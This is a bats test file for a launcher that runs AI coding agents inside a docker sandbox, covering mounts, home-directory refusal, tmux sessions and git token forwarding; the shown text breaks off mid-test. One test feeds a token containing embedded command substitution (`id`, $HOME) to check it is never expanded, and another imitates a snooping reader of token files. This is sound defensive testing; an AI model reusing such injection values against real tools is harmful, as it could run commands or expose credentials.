#!/usr/bin/env bats
# The installed launchers: argument forwarding, the sandbox-* flags, the tmux
# modes, the update nudge, and the doctor report.

load '../helper'

setup() {
    common_setup
    # The launchers use the real `id -u` (no test seams in a user-facing
    # script), so line the fake identity up with it.
    export SANDBOX_FAKE_UID; SANDBOX_FAKE_UID=$(id -u)
    export SANDBOX_FAKE_GID; SANDBOX_FAKE_GID=$(id -g)
    export FAKE_DOCKER_NEW_VOL_UID="$SANDBOX_FAKE_UID"
    export FAKE_TMUX_STATE="$TESTDIR/tmux"
    export FAKE_TMUX_LOG="$TESTDIR/tmux.log"
    export FAKE_DOCKER_ARGV="$TESTDIR/docker.argv"
    export FAKE_DOCKER_ENV="$TESTDIR/docker.env"
    export FAKE_CURL_LOG="$TESTDIR/curl.log"
    export FAKE_INSTALLER_DIR="$REPO_ROOT/install"
    mkdir -p "$FAKE_TMUX_STATE"
    : > "$FAKE_TMUX_LOG"; : > "$FAKE_DOCKER_ARGV"; : > "$FAKE_DOCKER_ENV"; : > "$FAKE_CURL_LOG"
    # A stand-in for the host's docker socket. --sandbox-docker refuses to
    # mount a path that is not there, and the host running the suite may have
    # no docker at all — GitHub's macOS runners do not — so the fake daemon is
    # pointed at a file this test owns rather than at the real /var/run one.
    FAKE_SOCK="$TESTDIR/docker.sock"
    : > "$FAKE_SOCK"
    export FAKE_DOCKER_ENDPOINT="unix://$FAKE_SOCK"
    bash "$(installer claude)" >/dev/null 2>&1
    LAUNCH="$HOME/.local/bin/claude-sandbox"
    PROJECT="$TESTDIR/my project"
    mkdir -p "$PROJECT"
    : > "$FAKE_DOCKER_LOG"
}
teardown() { common_teardown; }

argv_has() {
    grep -qxF -- "$1" "$FAKE_DOCKER_ARGV" \
        || { printf -- '--- argv ---\n%s\n' "$(cat "$FAKE_DOCKER_ARGV")" >&2
             fail_with "expected an exact argument: $1"; }
}
tmux_log_has() {
    grep -qF -- "$1" "$FAKE_TMUX_LOG" \
        || { printf -- '--- tmux ---\n%s\n' "$(cat "$FAKE_TMUX_LOG")" >&2
             fail_with "expected a tmux call containing: $1"; }
}
refute_tmux_log() {
    if grep -qF -- "$1" "$FAKE_TMUX_LOG"; then
        printf -- '--- tmux ---\n%s\n' "$(cat "$FAKE_TMUX_LOG")" >&2
        fail_with "expected NO tmux call containing: $1"
    fi
    return 0
}

# --- the normal path -------------------------------------------------------

@test "launcher mounts the current directory and nothing else" {
    cd "$PROJECT"
    # The *physical* path, not bash's logical $PWD: one project reached through
    # a symlink must not look like two, or it gets two memory stores. (On macOS
    # these differ — /var vs /private/var. The PowerShell launcher has always
    # reported the physical path; the two now agree.)
    local here; here=$(pwd -P)
    run bash "$LAUNCH"
    assert_success
    argv_has "$here:$here"
    argv_has "claude-config-testuser:/home/agent/.claude"
    argv_has "claude-local-testuser:/home/agent/.local"
    argv_has "--cap-drop=ALL"
    argv_has "--security-opt=no-new-privileges"
}

# --- the session's terminal --------------------------------------------------
# docker refuses `-t` when its input is not a terminal, and every script, pipe
# and cron job is that. In v1.8.1 and up to v1.10.0 none could start a session.

# The words of the session's docker command before its --init.
tty_words() {
    awk '/^--- invocation ---$/ { n = 0; w = ""; next }
         { n++ }
         n == 1 && $0 != "run" { n = 99 }
         n > 1 && n < 99 { if ($0 == "--init") { print "[" w " ]"; n = 99 } else w = w " " $0 }' "$FAKE_DOCKER_ARGV"
}

@test "terminal: docker is asked for one only where the caller has one on both sides" {
    cd "$PROJECT"
    local case want
    for case in '0 1|[ -it --rm ]' '|[ -i --rm ]' '1|[ -i --rm ]' '0|[ --rm ]'; do
        want=${case#*|}
        : > "$FAKE_DOCKER_ARGV"
        SANDBOX_FAKE_TERMINALS=${case%%|*} run bash "$LAUNCH" -p hello
        assert_success
        [ "$(tty_words)" = "$want" ] || fail_with "with terminals at \"${case%%|*}\": $(tty_words), not $want"
    done
}

@test "terminal: what is a terminal is asked of the descriptors themselves" {
    # The seam above answers for them in every other test.
    unset SANDBOX_FAKE_TERMINALS
    cd "$PROJECT"
    run bash "$LAUNCH" -p hello < /dev/null
    assert_success
    [ "$(tty_words)" = '[ -i --rm ]' ] || fail_with "with no terminal: $(tty_words)"
    script --version 2>/dev/null | grep -q util-linux || skip "no util-linux script here to lend a terminal"
    : > "$FAKE_DOCKER_ARGV"
    run script -qec "bash '$LAUNCH'" /dev/null
    assert_success
    [ "$(tty_words)" = '[ -it --rm ]' ] || fail_with "at a terminal: $(tty_words)"
    : > "$FAKE_DOCKER_ARGV"
    run script -qec "bash '$LAUNCH' -p hello > '$TESTDIR/out'" /dev/null
    [ "$(tty_words)" = '[ --rm ]' ] || fail_with "at a terminal, into a file: $(tty_words)"
}

# --- starting in the home directory ----------------------------------------

@test "home: a session is not started in the home directory, nor above it, by any name" {
    local d
    mkdir -p "$HOME/code"
    ln -s "$HOME" "$TESTDIR/link-home"
    for d in "$HOME" "$TESTDIR" "$TESTDIR/link-home" /; do
        : > "$FAKE_DOCKER_LOG"
        cd "$d"
        run bash "$LAUNCH"
        assert_failure
        assert_output_contains 'your home directory, and the agent would get everything in it'
        assert_output_contains 'SANDBOX_ALLOW_HOME=1'
        refute_docker_ran 'docker run'
    done
    cd "$HOME"
    run bash "$LAUNCH"
    assert_output_contains 'is your home directory'
    cd "$TESTDIR"
    run bash "$LAUNCH"
    assert_output_contains 'contains your home directory'
}

@test "home: a project in it is where sessions belong, and the setting overrides" {
    mkdir -p "$HOME/code"
    cd "$HOME/code"
    run bash "$LAUNCH"
    assert_success
    cd "$HOME"
    SANDBOX_ALLOW_HOME=0 run bash "$LAUNCH"
    assert_failure
    SANDBOX_ALLOW_HOME=1 run bash "$LAUNCH"
    assert_success
    argv_has "$(pwd -P):$(pwd -P)"
}

@test "home: refused before a tmux session exists, and the setting goes into the pane" {
    cd "$HOME"
    run bash "$LAUNCH" --sandbox-tmux-detached
    assert_failure
    refute_tmux_log 'new-session'
    SANDBOX_ALLOW_HOME=1 run bash "$LAUNCH" --sandbox-tmux-detached
    assert_success
    tmux_log_has ' SANDBOX_ALLOW_HOME=1 '
}

@test "home: doctor says it of the project mount" {
    cd "$HOME"
    run bash "$LAUNCH" --sandbox-doctor
    assert_output_contains "project mount       REFUSED — $(pwd -P) is your home directory"
}

@test "rootless: doctor says that a session there cannot change the project, and only there" {
    cd "$PROJECT"
    FAKE_DOCKER_ROOTLESS=1 run bash "$LAUNCH" --sandbox-doctor
    assert_output_contains 'ROOTLESS: the agent can read your project and not change it.'
    run bash "$LAUNCH" --sandbox-doctor
    refute_output_contains 'ROOTLESS'
}

# --- PID 1 -----------------------------------------------------------------
# Without --init the agent is PID 1, and every process orphaned inside the
# container is reparented to it. Neither Claude Code nor node reaps children
# it did not spawn, so each became a zombie that lasted the whole session.

@test "the claude session runs under docker's init, which reaps orphans" {
    cd "$PROJECT"
    run bash "$LAUNCH"
    assert_success
    assert_session_flag "--init" "claude-sandbox-testuser"
}

@test "the claude session keeps its init with the opt-ins and agent flags" {
    local data="$TESTDIR/shared data"
    mkdir -p "$data"
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-docker --sandbox-ro "$data" --dangerously-skip-permissions
    assert_success
    assert_session_flag "--init" "claude-sandbox-testuser"
}

@test "the codex session runs under docker's init, which reaps orphans" {
    bash "$(installer codex)" >/dev/null 2>&1
    cd "$PROJECT"
    : > "$FAKE_DOCKER_ARGV"
    FAKE_CODEX_VERSION=1.2.3 run bash "$HOME/.local/bin/codex-sandbox"
    assert_success
    assert_session_flag "--init" "codex-sandbox-testuser"
}

# --- one mount point would be one project identity -------------------------
# Both agents key their per-project state on the working directory string:
# Claude Code's ~/.claude/projects/<cwd-slug>/ holds the session transcripts
# and memory, and Codex records the cwd in every rollout. Mounting every
# project at a fixed /workspace made them all one project to the agent.

@test "the container's working directory mirrors the host path" {
    cd "$PROJECT"
    # $PROJECT contains a space, so this also proves the path survives as one
    # argument on both the mount and -w (the argv file is one arg per line).
    local here; here=$(pwd -P)
    run bash "$LAUNCH"
    assert_success
    argv_has "-w"
    argv_has "$here"
}

@test "two project directories get two different container paths" {
    local a b
    mkdir -p "$TESTDIR/alpha" "$TESTDIR/beta"
    cd "$TESTDIR/alpha"; a=$(pwd -P)
    run bash "$LAUNCH"
    assert_success
    argv_has "$a:$a"

    : > "$FAKE_DOCKER_ARGV"
    cd "$TESTDIR/beta"; b=$(pwd -P)
    run bash "$LAUNCH"
    assert_success
    argv_has "$b:$b"
    [ "$a" != "$b" ] || fail_with "the fixture directories should differ"
    grep -qxF -- "$a:$a" "$FAKE_DOCKER_ARGV" \
        && fail_with "the second launch reused the first project's path"
    return 0
}

@test "SANDBOX_WORKDIR pins the old fixed mount" {
    cd "$PROJECT"
    local here; here=$(pwd -P)
    SANDBOX_WORKDIR=/workspace run bash "$LAUNCH"
    assert_success
    argv_has "$here:/workspace"
    argv_has "/workspace"
}

@test "a directory that cannot be mirrored falls back to /workspace and says so" {
    cd "$PROJECT"
    local p
    # The bare system directories would mount the host over the image (/ too, and
    # that one has the home directory in it, and is refused);
    # /home/agent is the agent's own home, which a host user actually named
    # `agent` would otherwise expose in full.
    for p in /usr /home /home/agent /home/agent/work; do
        : > "$FAKE_DOCKER_ARGV"
        SANDBOX_FAKE_PWD="$p" run bash "$LAUNCH"
        assert_success
        assert_output_contains "cannot mirror $p inside the container"
        argv_has "$p:/workspace"
    done
}

@test "a directory beneath a system one is still mirrored" {
    cd "$PROJECT"
    # Only the exact system paths are reserved. /opt/proj (or macOS's
    # /var/folders/xx/proj, where the suite's own temp dirs live) just creates
    # a directory inside the container and is safe to mirror.
    SANDBOX_FAKE_PWD=/opt/proj run bash "$LAUNCH"
    assert_success
    refute_output_contains 'cannot mirror'
    argv_has "/opt/proj:/opt/proj"
}

@test "launcher forwards arguments verbatim, spaces and all" {
    cd "$PROJECT"
    run bash "$LAUNCH" --dangerously-skip-permissions -p "two words here"
    assert_success
    argv_has "claude"
    argv_has "--dangerously-skip-permissions"
    argv_has "-p"
    argv_has "two words here"
}

@test "launcher sanitises the container name but keeps it recognisable" {
    cd "$PROJECT"
    run bash "$LAUNCH"
    assert_success
    grep -qE '^claude-testuser-my-project-[0-9]+$' "$FAKE_DOCKER_ARGV"
}

@test "launcher refuses clearly when the image is missing" {
    rm -f "$FAKE_DOCKER_STATE/images/claude-sandbox-testuser.labels"
    cd "$PROJECT"
    run bash "$LAUNCH"
    assert_failure
    assert_output_contains 'does not exist'
    assert_output_contains 'install/claude.sh | bash'
}

@test "launcher reports an unreachable daemon rather than a docker stack trace" {
    rm -f "$FAKE_DOCKER_STATE/images/claude-sandbox-testuser.labels"
    cd "$PROJECT"
    FAKE_DOCKER_INFO_RC=1 run bash "$LAUNCH"
    assert_failure
    assert_output_contains 'cannot reach the docker daemon'
}

# --- sandbox flags ---------------------------------------------------------

@test "--sandbox-version and --sandbox-help do not start a container" {
    run bash "$LAUNCH" --sandbox-version
    assert_success
    [ "$output" = "$(cat "$REPO_ROOT/VERSION")" ]
    run bash "$LAUNCH" --sandbox-help
    assert_success
    assert_output_contains '--sandbox-tmux'
    refute_docker_ran 'docker run'
}

@test "sandbox flags are only intercepted in first position" {
    cd "$PROJECT"
    run bash "$LAUNCH" --print --sandbox-version
    assert_success
    argv_has "--sandbox-version"
    argv_has "--print"
}

@test "--sandbox-doctor reports image, volumes and UIDs" {
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains 'claude-sandbox-testuser'
    assert_output_contains 'volume claude-config-testuser ok'
    assert_output_contains 'volume claude-local-testuser ok'
    assert_output_contains "image agent UID     $(id -u)"
}

@test "--sandbox-doctor with SANDBOX_NO_GIT set says git is switched off, and lists nothing a launch would not pass" {
    export FAKE_GIT_NAME='Ada Lovelace' FAKE_GIT_EMAIL=ada@example.com
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=s3cret
    run bash "$LAUNCH" --sandbox-doctor
    assert_output_contains '  git identity        Ada Lovelace <ada@example.com>'
    assert_output_contains '  git credential      available for github.com'
    SANDBOX_NO_GIT=1 run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains '  git                 switched off for this launch (SANDBOX_NO_GIT): no identity and no credential is passed'
    refute_output_contains 'git identity'
    refute_output_contains 'git credential'
    refute_output_contains 'Ada Lovelace'
}

@test "--sandbox-doctor flags a UID mismatch instead of hiding it" {
    printf 'sandbox.agent_uid=99999\n' > "$FAKE_DOCKER_STATE/images/claude-sandbox-testuser.labels"
    run bash "$LAUNCH" --sandbox-doctor
    assert_output_contains 'MISMATCH'
    assert_output_contains 're-run the installer'
}

@test "--sandbox-doctor names the mount it will use for this directory" {
    cd "$PROJECT"
    local here; here=$(pwd -P)
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains "project mount       $here -> $here"
}

@test "--sandbox-doctor reports state pooled under the old fixed mount" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    refute_output_contains 'legacy state'
    FAKE_DOCKER_LEGACY_PROJECTS=1 run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains 'legacy state        projects/-workspace'
    assert_output_contains 'ls /v/projects'
}

@test "--sandbox-doctor reports a missing image without crashing" {
    rm -f "$FAKE_DOCKER_STATE/images/claude-sandbox-testuser.labels"
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains 'image               MISSING'
}

@test "--sandbox-upgrade re-runs the installer" {
    : > "$FAKE_DOCKER_LOG"
    run bash "$LAUNCH" --sandbox-upgrade --force
    assert_success
    grep -q 'install/claude.sh' "$FAKE_CURL_LOG"
    assert_docker_ran 'docker build'
}

# --- the update nudge ------------------------------------------------------

@test "a newer upstream version produces one nudge, not a launch failure" {
    cd "$PROJECT"
    SANDBOX_NO_UPDATE_CHECK= FAKE_UPSTREAM_VERSION=99.0.0 run bash "$LAUNCH"
    assert_success
    assert_output_contains 'of the sandbox is available'
    assert_output_contains '--sandbox-upgrade'
}

@test "an up-to-date upstream version says nothing" {
    cd "$PROJECT"
    SANDBOX_NO_UPDATE_CHECK= FAKE_UPSTREAM_VERSION=0.0.1 run bash "$LAUNCH"
    assert_success
    refute_output_contains 'is available'
}

@test "the version check runs at most once a day" {
    cd "$PROJECT"
    SANDBOX_NO_UPDATE_CHECK= FAKE_UPSTREAM_VERSION=99.0.0 run bash "$LAUNCH"
    SANDBOX_NO_UPDATE_CHECK= FAKE_UPSTREAM_VERSION=99.0.0 run bash "$LAUNCH"
    SANDBOX_NO_UPDATE_CHECK= FAKE_UPSTREAM_VERSION=99.0.0 run bash "$LAUNCH"
    [ "$(grep -c 'VERSION' "$FAKE_CURL_LOG")" -eq 1 ]
}

@test "a failing version check is silent and never blocks the launch" {
    cd "$PROJECT"
    SANDBOX_NO_UPDATE_CHECK= FAKE_VERSION_FETCH_FAIL=1 run bash "$LAUNCH"
    assert_success
    refute_output_contains 'is available'
    assert_docker_ran 'docker run'
}

@test "SANDBOX_NO_UPDATE_CHECK stops the network call entirely" {
    cd "$PROJECT"
    SANDBOX_NO_UPDATE_CHECK=1 FAKE_UPSTREAM_VERSION=99.0.0 run bash "$LAUNCH"
    assert_success
    [ ! -s "$FAKE_CURL_LOG" ]
}

# --- tmux ------------------------------------------------------------------

@test "--sandbox-tmux creates a session named for the project and attaches" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-tmux --dangerously-skip-permissions
    assert_success
    tmux_log_has 'new-session -d -s claude-my-project'
    tmux_log_has 'attach-session'
    tmux_log_has 'set-environment'
}

@test "--sandbox-tmux passes the agent arguments into the session command" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-tmux --dangerously-skip-permissions
    assert_success
    tmux_log_has '--dangerously-skip-permissions'
    tmux_log_has 'press Enter to close'
}

@test "--sandbox-tmux attaches to an existing session for the same directory" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-tmux
    : > "$FAKE_TMUX_LOG"
    run bash "$LAUNCH" --sandbox-tmux
    assert_success
    assert_output_contains 'attaching to the existing session'
    refute_tmux_log 'new-session'
}

@test "two projects with the same basename get separate sessions" {
    mkdir -p "$TESTDIR/a/shared" "$TESTDIR/b/shared"
    cd "$TESTDIR/a/shared"
    run bash "$LAUNCH" --sandbox-tmux
    assert_success
    : > "$FAKE_TMUX_LOG"
    cd "$TESTDIR/b/shared"
    run bash "$LAUNCH" --sandbox-tmux
    assert_success
    tmux_log_has 'new-session'
    [ "$(find "$FAKE_TMUX_STATE/sessions" -type f | wc -l)" -eq 2 ]
    grep -qE 'new-session -d -s claude-shared-[0-9a-f]{6}' "$FAKE_TMUX_LOG"
}

@test "two projects with the same basename: the second finds its session after the first's has ended" {
    mkdir -p "$TESTDIR/a/shared" "$TESTDIR/b/shared"
    cd "$TESTDIR/a/shared"
    run bash "$LAUNCH" --sandbox-tmux
    assert_success
    cd "$TESTDIR/b/shared"
    run bash "$LAUNCH" --sandbox-tmux
    assert_success
    # Up to v1.11.0 the plain name was looked at first, was free, and was taken.
    rm "$FAKE_TMUX_STATE/sessions/claude-shared"
    : > "$FAKE_TMUX_LOG"
    run bash "$LAUNCH" --sandbox-tmux
    assert_success
    assert_output_contains 'attaching to the existing session claude-shared-'
    refute_tmux_log 'new-session'
    # The hash must also be the same through a link.
    ln -s "$TESTDIR/b/shared" "$TESTDIR/current"
    cd "$TESTDIR/current"
    run bash "$LAUNCH" --sandbox-tmux
    assert_success
    assert_output_contains "attaching to the existing session claude-shared-"
    refute_tmux_log "new-session"
    # And the first project has the plain name again, not the second's session.
    cd "$TESTDIR/a/shared"
    run bash "$LAUNCH" --sandbox-tmux
    assert_success
    tmux_log_has 'new-session -d -s claude-shared '
}

@test "--sandbox-tmux through a link goes back to the project's own session" {
    mkdir -p "$TESTDIR/links"
    ln -s "$PROJECT" "$TESTDIR/links/my-project"
    ln -s "$PROJECT" "$TESTDIR/links/other-name"
    local d
    # Started through the link, and by a name that is not the project's.
    cd "$TESTDIR/links/other-name"
    run bash "$LAUNCH" --sandbox-tmux
    assert_success
    tmux_log_has 'new-session -d -s claude-my-project '
    : > "$FAKE_TMUX_LOG"
    for d in "$PROJECT" "$TESTDIR/links/my-project" "$TESTDIR/links/other-name"; do
        cd "$d"
        run bash "$LAUNCH" --sandbox-tmux
        assert_success
        assert_output_contains 'attaching to the existing session claude-my-project'
    done
    refute_tmux_log 'new-session'
}

@test "--sandbox-tmux: a link that leads to another project now does not open the first one's session" {
    mkdir -p "$TESTDIR/a/shared" "$TESTDIR/b/shared"
    ln -s "$TESTDIR/a/shared" "$TESTDIR/current"
    cd "$TESTDIR/current"
    run bash "$LAUNCH" --sandbox-tmux
    assert_success
    rm "$TESTDIR/current"
    ln -s "$TESTDIR/b/shared" "$TESTDIR/current"
    cd "$TESTDIR/current"
    run bash "$LAUNCH" --sandbox-tmux
    assert_success
    refute_output_contains 'attaching to the existing'
    [ "$(grep -c '^tmux new-session' "$FAKE_TMUX_LOG")" -eq 2 ] || fail_with "no session of its own: $(cat "$FAKE_TMUX_LOG")"
}

@test "--sandbox-tmux in a directory with a dot in its name: started, attached to, and found again" {
    # tmux makes an underscore of the dot. Up to v1.10.0 the launcher went on
    # asking for the name with the dot, and the agent ran where nobody saw it.
    mkdir -p "$TESTDIR/next.js" "$TESTDIR/next_js"
    cd "$TESTDIR/next.js"
    run bash "$LAUNCH" --sandbox-tmux
    assert_success
    tmux_log_has 'new-session -d -s claude-next_js '
    tmux_log_has 'attach-session -t =claude-next_js'
    run bash "$LAUNCH" --sandbox-tmux
    assert_success
    assert_output_contains 'attaching to the existing session claude-next_js'
    [ "$(grep -c '^tmux new-session' "$FAKE_TMUX_LOG")" -eq 1 ] || fail_with "a second session: $(cat "$FAKE_TMUX_LOG")"
    # The directory that has that name outright is another project.
    cd "$TESTDIR/next_js"
    run bash "$LAUNCH" --sandbox-tmux
    assert_success
    refute_output_contains 'attaching to the existing'
    [ "$(grep -c '^tmux new-session' "$FAKE_TMUX_LOG")" -eq 2 ] || fail_with "no session of its own: $(cat "$FAKE_TMUX_LOG")"
}

@test "--sandbox-tmux-detached does not attach" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-tmux-detached
    assert_success
    tmux_log_has 'new-session'
    refute_tmux_log 'attach-session'
    assert_output_contains 'in the background'
}

@test "--sandbox-tmux-detached on a running session just says where it is" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-tmux-detached
    : > "$FAKE_TMUX_LOG"
    run bash "$LAUNCH" --sandbox-tmux-detached
    assert_success
    assert_output_contains 'already running'
    refute_tmux_log 'new-session'
}

@test "inside tmux, --sandbox-tmux runs directly instead of nesting" {
    cd "$PROJECT"
    TMUX=/tmp/fake-tmux-socket,123,0 run bash "$LAUNCH" --sandbox-tmux
    assert_success
    assert_output_contains 'already inside tmux'
    refute_tmux_log 'new-session'
    assert_docker_ran 'docker run'
}

# --- what a tmux pane inherits ------------------------------------------------
# A pane does not get the environment of the shell that asked for it. It gets
# the tmux server's, which is whatever shell started the server, possibly long
# ago and in another project. These run the pane's command the way a real
# server would (FAKE_TMUX_SERVER_ENV, see the fake tmux), in both directions: a
# setting the server was started with must not reach a session that did not
# ask, and a setting given at this launch must not be lost on the way in.

# pane_launch SERVER_ENV [launcher args...] — one fresh tmux launch from
# $PROJECT, in a pane whose server was started with SERVER_ENV.
pane_launch() {
    local server_env=$1; shift
    rm -rf "$FAKE_TMUX_STATE"; mkdir -p "$FAKE_TMUX_STATE"
    : > "$FAKE_TMUX_LOG"; : > "$FAKE_DOCKER_ARGV"; : > "$FAKE_DOCKER_ENV"
    cd "$PROJECT"
    FAKE_TMUX_SERVER_ENV="$server_env" run bash "$LAUNCH" "$@" --sandbox-tmux-detached
    assert_success
}
pane_out() { cat "$FAKE_TMUX_STATE/pane.out" 2>/dev/null; }
container_env_lacks() {
    if grep -q -- "^$1=" "$FAKE_DOCKER_ENV"; then
        printf -- '--- container env ---\n%s\n' "$(cat "$FAKE_DOCKER_ENV")" >&2
        fail_with "expected the container NOT to receive: $1"
    fi
}

@test "tmux: the pane runs the session, so these tests see what it was given" {
    pane_launch ''
    assert_session_flag "--cap-drop=ALL" "claude-sandbox-testuser"
}

@test "tmux: a server started under SANDBOX_DOCKER=1 does not hand later sessions the docker socket" {
    pane_launch 'SANDBOX_DOCKER=1'
    refute_session_flag "$FAKE_SOCK:/var/run/docker.sock" "claude-sandbox-testuser"
    refute_session_flag "--group-add" "claude-sandbox-testuser"
    case "$(pane_out)" in *"docker socket"*) fail_with "the pane announced docker mode: $(pane_out)" ;; esac
    # Asked for at this launch, it does arrive.
    pane_launch '' --sandbox-docker
    assert_session_flag "$FAKE_SOCK:/var/run/docker.sock" "claude-sandbox-testuser"
}

@test "tmux: a server started under SANDBOX_GIT=1 does not hand later sessions a credential" {
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=s3cret
    pane_launch 'SANDBOX_GIT=1'
    container_env_lacks SANDBOX_GIT_TOKEN
    container_env_lacks SANDBOX_GIT_USER
    pane_launch '' --sandbox-git
    container_env_has "SANDBOX_GIT_TOKEN=s3cret"
}

# A TMPDIR of this test's own that a token may be written in, whatever the
# umask of whoever runs the suite.
own_tmpdir() { mkdir -p "$TESTDIR/t"; chmod 700 "$TESTDIR/t"; export TMPDIR="$TESTDIR/t"; }

# What is left of the files a token is handed over in, wherever they may be.
token_files() { find "$TESTDIR" -name 'agent-sandbox-git.*' 2>/dev/null; }

@test "tmux: the token a pane forwards is the launching shell's, and never the tmux server's" {
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=from-the-helper
    own_tmpdir
    GH_TOKEN=the-callers pane_launch 'GH_TOKEN=the-servers GITHUB_TOKEN=the-servers-too' --sandbox-git
    container_env_has "SANDBOX_GIT_TOKEN=the-callers"
    # The other name, where the server has the one that comes first.
    GITHUB_TOKEN=the-callers-too pane_launch 'GH_TOKEN=the-servers' --sandbox-git
    container_env_has "SANDBOX_GIT_TOKEN=the-callers-too"
    # Both, and the first wins, as outside tmux.
    GH_TOKEN=first GITHUB_TOKEN=second pane_launch '' --sandbox-git
    container_env_has "SANDBOX_GIT_TOKEN=first"
    # By the variable as by the flag.
    SANDBOX_GIT=1 GH_TOKEN=the-callers pane_launch 'GH_TOKEN=the-servers'
    container_env_has "SANDBOX_GIT_TOKEN=the-callers"
    # A shell that has none: the server's is not used in its place.
    pane_launch 'GH_TOKEN=the-servers GITHUB_TOKEN=the-servers-too' --sandbox-git
    container_env_has "SANDBOX_GIT_TOKEN=from-the-helper"
    [ -z "$(token_files)" ] || fail_with "left behind: $(token_files)"
}

@test "tmux: the token is the launching shell's with --sandbox-git after --sandbox-tmux as well" {
    # The words after --sandbox-tmux are the pane's launch to read, and it
    # takes flags of the launcher's from the front of them.
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=from-the-helper
    export FAKE_TMUX_SERVER_ENV='GH_TOKEN=the-servers'
    mkdir -p "$TESTDIR/data"
    own_tmpdir
    cd "$PROJECT"
    GH_TOKEN=the-callers run bash "$LAUNCH" --sandbox-tmux-detached --sandbox-git
    assert_success
    container_env_has "SANDBOX_GIT_TOKEN=the-callers"
    rm -rf "$FAKE_TMUX_STATE"; mkdir -p "$FAKE_TMUX_STATE"; : > "$FAKE_DOCKER_ENV"
    GH_TOKEN=the-callers run bash "$LAUNCH" --sandbox-tmux --sandbox-ro "$TESTDIR/data" --sandbox-git --resume
    assert_success
    container_env_has "SANDBOX_GIT_TOKEN=the-callers"
    rm -rf "$FAKE_TMUX_STATE"; mkdir -p "$FAKE_TMUX_STATE"; : > "$FAKE_DOCKER_ENV"
    run bash "$LAUNCH" --sandbox-tmux-detached --sandbox-git
    assert_success
    container_env_has "SANDBOX_GIT_TOKEN=from-the-helper"
    [ -z "$(token_files)" ] || fail_with "left behind: $(token_files)"
}

@test "tmux: GitHub Enterprise's tokens, which gh reads, are the launching shell's too" {
    export FAKE_GIT_ORIGIN=https://git.example.com/ada/looms.git
    export FAKE_GH_TOKEN=from-gh
    GH_ENTERPRISE_TOKEN=the-callers pane_launch 'GH_ENTERPRISE_TOKEN=the-servers' --sandbox-git
    container_env_has "SANDBOX_GIT_TOKEN=the-callers"
    GITHUB_ENTERPRISE_TOKEN=the-callers-too pane_launch 'GH_ENTERPRISE_TOKEN=the-servers' --sandbox-git
    container_env_has "SANDBOX_GIT_TOKEN=the-callers-too"
    pane_launch 'GH_ENTERPRISE_TOKEN=the-servers GITHUB_ENTERPRISE_TOKEN=the-servers-too' --sandbox-git
    container_env_has "SANDBOX_GIT_TOKEN=from-gh"
}

@test "tmux: two hosts receive both tokens from one launching shell" {
    fake_clone "$PROJECT/one" https://github.com/ada/one.git
    fake_clone "$PROJECT/two" https://git.example.org/ada/two.git
    own_tmpdir
    GH_TOKEN=public-caller GH_ENTERPRISE_TOKEN=enterprise-caller \
        pane_launch 'GH_TOKEN=public-server GH_ENTERPRISE_TOKEN=enterprise-server' --sandbox-git
    argv_has "GIT_CONFIG_KEY_0=credential.https://github.com.helper"
    argv_has "GIT_CONFIG_KEY_1=credential.https://git.example.org.helper"
    container_env_has "SANDBOX_GIT_TOKEN=public-caller"
    container_env_has "SANDBOX_GIT_TOKEN_2=enterprise-caller"
    # Each host's helper reads its own.
    argv_has 'GIT_CONFIG_VALUE_0=!f(){ test "$1" = get && printf "username=%s\npassword=%s\n" "$SANDBOX_GIT_USER" "$SANDBOX_GIT_TOKEN"; }; f'
    argv_has 'GIT_CONFIG_VALUE_1=!f(){ test "$1" = get && printf "username=%s\npassword=%s\n" "$SANDBOX_GIT_USER_2" "$SANDBOX_GIT_TOKEN_2"; }; f'
    refute_tmux_log 'enterprise-caller'
    argv_lacks 'enterprise-caller'
}

@test "tmux: a token is on no command line, and its file is for its owner alone and gone once read" {
    # A tmux that looks at the file before it runs the pane, as somebody else
    # on the machine might.
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    local token='ghp_s3cret$HOME`id`"q'\'' z'
    mkdir -p "$TESTDIR/look"
    own_tmpdir
    cat > "$TESTDIR/look/tmux" <<SH
#!/usr/bin/env bash
case "\$1" in new-session)
    for f in "$TESTDIR"/t/agent-sandbox-git.*; do
        { ls -l "\$f" | cut -c1-10; cat "\$f" | tr '\\0' '\\n'; } >> "$TESTDIR/seen"
    done ;;
esac
exec "$REPO_ROOT/tests/fixtures/fakebin/tmux" "\$@"
SH
    chmod +x "$TESTDIR/look/tmux"
    umask 000
    GH_TOKEN="$token" PATH="$TESTDIR/look:$PATH" pane_launch '' --sandbox-git
    [ "$(cat "$TESTDIR/seen")" = "-rw-------
GH_TOKEN=$token
." ] || fail_with "the file was: $(cat "$TESTDIR/seen")"
    container_env_has "SANDBOX_GIT_TOKEN=$token"
    ! grep -q 's3cret' "$FAKE_TMUX_LOG" || fail_with "the token is in tmux's command line"
    ! grep -q 's3cret' "$FAKE_DOCKER_ARGV" || fail_with "the token is in docker's command line"
    [ -z "$(token_files)" ] || fail_with "left behind: $(token_files)"
}

@test "tmux: a token's file is in the user's runtime directory where there is one, else in TMPDIR" {
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    mkdir -p "$TESTDIR/run"
    chmod 700 "$TESTDIR/run"
    own_tmpdir
    local run tmp
    run=$(cd "$TESTDIR/run" && pwd -P)
    tmp=$(cd "$TMPDIR" && pwd -P)
